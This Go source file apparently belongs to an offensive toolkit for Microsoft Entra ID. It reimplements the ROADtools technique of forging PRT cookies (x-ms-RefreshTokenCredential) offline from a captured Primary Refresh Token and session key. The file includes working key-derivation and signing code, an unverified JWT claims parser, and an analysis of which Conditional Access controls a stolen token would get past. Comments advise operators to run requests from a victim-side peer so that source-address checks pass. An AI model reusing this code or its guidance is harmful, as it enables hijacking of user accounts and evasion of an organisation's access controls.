// Package entra implements the offline half of the ROADtools PRT chain: the
// cryptography and the claims reasoning, as pure functions.
//
// WHAT "FORGING A PRT" ACTUALLY MEANS, because the phrase hides a distinction
// that decides whether an operation can work at all:
//
//	A PRT IS NOT FORGEABLE. A Primary Refresh Token is issued by Entra ID. You
//	get one by registering a device and authenticating as a user — with a
//	password, a refresh token, a certificate or Windows Hello. No amount of
//	local computation produces one, and a tool that claims to "forge" a PRT is
//	describing a request it still has to make with credentials it still has to
//	have.
//
//	THE PRT COOKIE IS FORGEABLE, and that is the interesting part. Given a PRT
//	and the session key issued with it, the `x-ms-RefreshTokenCredential`
//	assertion is a JWT YOU sign yourself, offline, as often as you like and
//	with whatever nonce the service asks for. That is what this package does,
//	and it is why a leaked PRT + session key pair is worth as much as a
//	password that never expires until the PRT does.
//
// CREDIT. The technique is Dirk-jan Mollema's (ROADtools / roadtx), building on
// his own ROADtoken and on Lee Christensen's RequestAADRefreshToken. What is
// reimplemented here is the derivation and the claims analysis; the design of
// the attack is theirs.
//
// WHAT THIS PACKAGE DELIBERATELY DOES NOT DO. It makes no network calls. Device
// registration, the PRT request and Intune enrolment all talk to Microsoft, and
// they must run FROM THE PEER rather than from the controller — not for
// tidiness, but because Conditional Access evaluates the source address. A
// device registered from the operator's own egress and then used from a victim
// network is a device whose two halves disagree, and the sign-in logs say so.
package entra

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"sort"
	"strings"
	"time"
)

// kdfLabel is the fixed label Entra's secure-conversation KDF uses. It is not a
// guess: the same ASCII string appears in ROADtools' roadlib and in the Windows
// CloudAP plugin that produces these cookies.
var kdfLabel = []byte("AzureAD-SecureConversation")

// DeriveSessionKey implements the SP800-108 counter-mode KDF with HMAC-SHA256
// that Entra uses to turn a PRT session key into the key a PRT cookie is signed
// with.
//
// THE LAYOUT IS FIXED AND EVERY FIELD MATTERS:
//
//	fixed  = label || 0x00 || context || uint32be(outputBits)
//	output = HMAC-SHA256(sessionKey, uint32be(counter=1) || fixed)
//
// 32 bytes out means exactly one HMAC block, so there is one iteration and the
// counter is always 1. Written out rather than looped, because a loop here would
// imply a generality the callers do not have.
func DeriveSessionKey(sessionKey, context []byte) ([]byte, error) {
	if len(sessionKey) == 0 {
		return nil, errors.New("no session key: the PRT's session key is what signs " +
			"the cookie, and without it the PRT alone is not usable")
	}
	fixed := make([]byte, 0, len(kdfLabel)+1+len(context)+4)
	fixed = append(fixed, kdfLabel...)
	fixed = append(fixed, 0x00)
	fixed = append(fixed, context...)
	var l [4]byte
	binary.BigEndian.PutUint32(l[:], 32*8) // output length in BITS, not bytes
	fixed = append(fixed, l[:]...)

	var ctr [4]byte
	binary.BigEndian.PutUint32(ctr[:], 1)

	m := hmac.New(sha256.New, sessionKey)
	m.Write(ctr[:])
	m.Write(fixed)
	return m.Sum(nil), nil
}

// CookieOptions is what a PRT cookie needs.
type CookieOptions struct {
	// PRT is the refresh token itself, as issued by Entra.
	PRT string
	// SessionKey is the 32-byte key issued with the PRT. For a PRT obtained
	// with a device certificate it arrives encrypted to the device's transport
	// key; decrypting it is the device's job, not this package's.
	SessionKey []byte
	// Nonce is the request_nonce the service asked for. OPTIONAL, and the
	// difference matters: a cookie without one is accepted by some endpoints
	// and rejected by the ones that matter, so leaving it out is a choice to
	// be made deliberately rather than by forgetting.
	Nonce string
	// Context, if set, is used instead of fresh randomness. Only tests should
	// set it: a fixed context makes the cookie reproducible, which is useful
	// for a known-answer test and wrong everywhere else.
	Context []byte
}

// ForgePRTCookie builds the x-ms-RefreshTokenCredential assertion.
//
// KDF VERSION 2, which is what current Entra expects. The difference from v1 is
// small and load-bearing: the KDF context is not just the random bytes from the
// header, it is those bytes FOLLOWED BY the SHA-256 of the payload. So the
// signing key depends on the payload, and a cookie whose body is edited after
// signing does not merely fail its signature — it was signed with a key derived
// from different bytes.
//
// THE PAYLOAD IS HASHED AS THE EXACT BYTES THAT ARE ENCODED, and the one place
// to be careful is here.
//
// IN GO THE HAZARD IS SMALLER THAN IT LOOKS, and the first version of this
// comment overstated it. json.Marshal on a map[string]string sorts its keys, so
// a second marshal of the same map is byte-identical — measured by a
// falsification that re-serialised the payload and changed the output not at
// all. The risk is real only if the payload gains a field, becomes a struct
// (where order follows declaration), or is built twice from different sources.
// The code hashes the single `body` slice it then encodes, so none of those can
// arise, and the test would catch a change to a two-serialisation shape.
func ForgePRTCookie(opt CookieOptions) (string, error) {
	if strings.TrimSpace(opt.PRT) == "" {
		return "", errors.New("no PRT: there is nothing to wrap. A PRT is issued by " +
			"Entra and cannot be computed here — obtain one with a registered device " +
			"and credentials first")
	}
	if len(opt.SessionKey) != 32 {
		return "", fmt.Errorf("session key is %d bytes, want 32: Entra issues a "+
			"256-bit session key with the PRT, and a key of another length means the "+
			"wrong field was captured (often the encrypted blob rather than the "+
			"decrypted key)", len(opt.SessionKey))
	}

	ctx := opt.Context
	if len(ctx) == 0 {
		var err error
		ctx, err = randomBytes(24)
		if err != nil {
			return "", err
		}
	}

	// The payload, serialised once and reused for both the hash and the body.
	payload := map[string]string{
		"refresh_token": opt.PRT,
		"is_primary":    "true",
	}
	if opt.Nonce != "" {
		payload["request_nonce"] = opt.Nonce
	}
	body, err := json.Marshal(payload)
	if err != nil {
		return "", err
	}

	header := map[string]any{
		"alg":     "HS256",
		"ctx":     base64.StdEncoding.EncodeToString(ctx),
		"kdf_ver": 2,
	}
	head, err := json.Marshal(header)
	if err != nil {
		return "", err
	}

	// v2: the KDF context is the random bytes plus the hash of the body that
	// will be signed.
	sum := sha256.Sum256(body)
	derived, err := DeriveSessionKey(opt.SessionKey, append(append([]byte{}, ctx...), sum[:]...))
	if err != nil {
		return "", err
	}

	signing := b64url(head) + "." + b64url(body)
	m := hmac.New(sha256.New, derived)
	m.Write([]byte(signing))
	return signing + "." + base64.RawURLEncoding.EncodeToString(m.Sum(nil)), nil
}

func b64url(b []byte) string { return base64.RawURLEncoding.EncodeToString(b) }

// ── claims ────────────────────────────────────────────────────────────────

// Claims is the subset of a token's body that decides what it can do.
type Claims struct {
	Audience  string   `json:"aud"`
	Issuer    string   `json:"iss"`
	TenantID  string   `json:"tid"`
	UPN       string   `json:"upn"`
	Name      string   `json:"name"`
	ObjectID  string   `json:"oid"`
	DeviceID  string   `json:"deviceid"`
	AMR       []string `json:"amr"`
	Expiry    int64    `json:"exp"`
	NotBefore int64    `json:"nbf"`
	AppID     string   `json:"appid"`
	Scope     string   `json:"scp"`
}

// ParseToken decodes a JWT's claims WITHOUT verifying its signature, and says so
// in its own name.
//
// NOT VERIFYING IS THE POINT, not a shortcut: these are tokens issued to someone
// else, signed by Entra with a key nobody here has. What matters operationally
// is what the token CLAIMS — which identity, which device, which authentication
// methods — and that is readable without the key. A function that pretended to
// verify would be claiming an assurance it cannot provide.
func ParseToken(tok string) (Claims, error) {
	var c Claims
	parts := strings.Split(strings.TrimSpace(tok), ".")
	// A JWT HAS THREE SEGMENTS AND A JSON HEADER, and both halves of that test
	// are needed.
	//
	// MEASURED: a PRT looks like "0.AXoA<base64ish>" — two segments, and the
	// second decodes as base64 perfectly well. A segment-count check alone let
	// it through, and the operator got "the claims segment is not JSON: invalid
	// character '\x01'" instead of being told that a PRT has no claims at all.
	notJWT := errors.New("not a JWT: a PRT is an OPAQUE refresh token, not a " +
		"token with readable claims. There is nothing to parse — what carries " +
		"claims is the access token you exchange it for")
	if len(parts) != 3 {
		return c, notJWT
	}
	if hb, herr := base64.RawURLEncoding.DecodeString(strings.TrimRight(parts[0], "=")); herr != nil {
		return c, notJWT
	} else {
		var head map[string]any
		if json.Unmarshal(hb, &head) != nil || head["alg"] == nil {
			return c, notJWT
		}
	}
	raw, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(parts[1], "="))
	if err != nil {
		// Some issuers pad; try the padded alphabet before giving up.
		if raw, err = base64.StdEncoding.DecodeString(parts[1]); err != nil {
			return c, fmt.Errorf("the claims segment is not base64url: %w", err)
		}
	}
	if err := json.Unmarshal(raw, &c); err != nil {
		return c, fmt.Errorf("the claims segment is not JSON: %w", err)
	}
	return c, nil
}

// HasMFA reports whether the token's own authentication-methods claim says a
// second factor was used.
//
// THIS IS THE CLAIM, NOT A GUARANTEE. Entra decides whether to honour it, and a
// policy configured to require a specific method (FIDO2, Authenticator number
// matching) is not satisfied by an `amr` that merely says "mfa".
func (c Claims) HasMFA() bool {
	for _, a := range c.AMR {
		switch strings.ToLower(a) {
		case "mfa", "otp", "fido", "hwk", "phr", "phm":
			return true
		}
	}
	return false
}

// Expired reports whether the token is past its expiry, and by how long.
func (c Claims) Expired(now time.Time) (bool, time.Duration) {
	if c.Expiry == 0 {
		return false, 0
	}
	exp := time.Unix(c.Expiry, 0)
	if now.After(exp) {
		return true, now.Sub(exp)
	}
	return false, exp.Sub(now)
}

// ── conditional access ────────────────────────────────────────────────────

// DeviceState is what Entra believes about the device a token came from.
type DeviceState struct {
	// Registered means the device object exists in Entra (an Azure AD
	// registered device). Device registration ALONE satisfies nothing in
	// Conditional Access.
	Registered bool
	// Compliant means Intune has evaluated the device against the tenant's
	// compliance policies and marked it compliant. This is the one that
	// satisfies "require device to be marked as compliant".
	Compliant bool
	// HybridJoined means the device is synchronised from on-premises AD. It
	// cannot be achieved by enrolling: it requires an on-prem computer object
	// and AAD Connect.
	HybridJoined bool
	// ManagedApp means the request comes from an approved client application
	// with app-protection policy applied. A forged PRT cookie in a plain HTTP
	// client is not one.
	ManagedApp bool
}

// Grant is one Conditional Access grant control.
type Grant string

const (
	GrantMFA          Grant = "Require multifactor authentication"
	GrantCompliant    Grant = "Require device to be marked as compliant"
	GrantHybridJoined Grant = "Require Hybrid Azure AD joined device"
	GrantApprovedApp  Grant = "Require approved client app"
	GrantAppProtect   Grant = "Require app protection policy"
	GrantPwdChange    Grant = "Require password change"
	GrantTerms        Grant = "Require terms of use"
)

// Verdict is whether one grant is satisfied, and why.
type Verdict struct {
	Grant     Grant  `json:"grant"`
	Satisfied bool   `json:"satisfied"`
	Why       string `json:"why"`
}

// Assessment is the answer to "will this get past Conditional Access".
type Assessment struct {
	Verdicts []Verdict `json:"verdicts"`
	// Honesty carries what the verdicts cannot cover. It is not decoration:
	// three of the four most common reasons a PRT-based sign-in fails are not
	// grant controls at all.
	Honesty []string `json:"honesty"`
}

// AssessConditionalAccess says which grant controls a token with these claims,
// from a device in this state, actually satisfies.
//
// WHY THIS IS A FUNCTION AND NOT A SENTENCE IN THE UI. "A PRT bypasses
// Conditional Access" is the claim that gets operators caught. A PRT satisfies
// DEVICE-based grants when the device is genuinely compliant or hybrid-joined,
// and it satisfies the MFA grant only if it CARRIES an MFA claim — which has to
// have come from a real second factor at some point. Everything else in
// Conditional Access is evaluated independently of the token, and a tool that
// says "bypassed" without separating these is lying by omission.
func AssessConditionalAccess(c Claims, d DeviceState) Assessment {
	var a Assessment
	add := func(g Grant, ok bool, why string) {
		a.Verdicts = append(a.Verdicts, Verdict{Grant: g, Satisfied: ok, Why: why})
	}

	if c.HasMFA() {
		add(GrantMFA, true, "the token's amr claim includes a second factor ("+
			strings.Join(c.AMR, ", ")+"). A PRT carries this only if a real MFA "+
			"happened when it was obtained or enriched — roadtx prtenrich exists "+
			"because the claim cannot be added locally.")
	} else {
		amr := "absent"
		if len(c.AMR) > 0 {
			amr = strings.Join(c.AMR, ", ")
		}
		add(GrantMFA, false, "the amr claim is "+amr+" — no second factor. This is "+
			"the grant a PRT does NOT bypass: the claim has to come from an actual "+
			"MFA, and no local computation adds it.")
	}

	switch {
	case d.Compliant:
		add(GrantCompliant, true, "Intune reports the device compliant, which is "+
			"what this grant checks. Note that compliance is Intune's verdict and it "+
			"can be withdrawn at the next check-in.")
	case d.Registered:
		add(GrantCompliant, false, "the device is registered but NOT compliant. "+
			"Registration alone satisfies nothing: this grant asks Intune, and Intune "+
			"evaluates the tenant's compliance policies — encryption, antivirus, OS "+
			"patch level. A device that reports none of those is marked "+
			"non-compliant.")
	default:
		add(GrantCompliant, false, "no device is registered, so there is nothing for "+
			"Intune to call compliant.")
	}

	if d.HybridJoined {
		add(GrantHybridJoined, true, "the device is hybrid-joined.")
	} else {
		add(GrantHybridJoined, false, "the device is not hybrid-joined, and this "+
			"CANNOT be reached by enrolling. A hybrid join requires a computer object "+
			"in on-premises AD and AAD Connect to synchronise it — it is a property "+
			"of the directory, not of the client.")
	}

	if d.ManagedApp {
		add(GrantApprovedApp, true, "the request claims an approved client app.")
		add(GrantAppProtect, true, "an app-protection policy is reported.")
	} else {
		add(GrantApprovedApp, false, "the request does not come from an approved "+
			"client app. A forged PRT cookie replayed from an HTTP client presents "+
			"whatever client id you choose, and policies on this grant check the "+
			"app's own attestation rather than the id.")
		add(GrantAppProtect, false, "no app-protection policy applies to a plain "+
			"HTTP client.")
	}

	add(GrantPwdChange, false, "a password-change requirement is not a token "+
		"property: Entra forces the interaction regardless of what the token says.")
	add(GrantTerms, false, "terms of use must be accepted interactively by the "+
		"user; a token cannot carry the acceptance.")

	sort.SliceStable(a.Verdicts, func(i, j int) bool {
		return a.Verdicts[i].Satisfied && !a.Verdicts[j].Satisfied
	})

	a.Honesty = []string{
		"THE THREE THINGS THIS DOES NOT MODEL, and they are the common reasons a " +
			"PRT sign-in fails anyway: sign-in risk and user risk (Identity " +
			"Protection evaluates them per request, independently of the token), " +
			"named locations and IP ranges (the SOURCE ADDRESS of the request is " +
			"what counts, which is why this must run from the peer and not from the " +
			"controller), and per-application policy, which can require anything on " +
			"this list for one app and nothing for another.",
		"A PRT IS NOT FORGEABLE. It is issued by Entra against a registered device " +
			"and credentials. What is forged here is the PRT COOKIE — the " +
			"x-ms-RefreshTokenCredential assertion — which you sign yourself with the " +
			"session key, as often as you like, until the PRT expires.",
		"EVERY STEP IS LOGGED on the other side. Device registration, the PRT " +
			"request and each token redemption appear in the tenant's sign-in and " +
			"audit logs with the device id this chain created. The technique is quiet " +
			"on the host, not on the directory.",
	}
	return a
}

// Satisfied returns the grants this assessment says are met.
func (a Assessment) Satisfied() []Grant {
	var out []Grant
	for _, v := range a.Verdicts {
		if v.Satisfied {
			out = append(out, v.Grant)
		}
	}
	return out
}
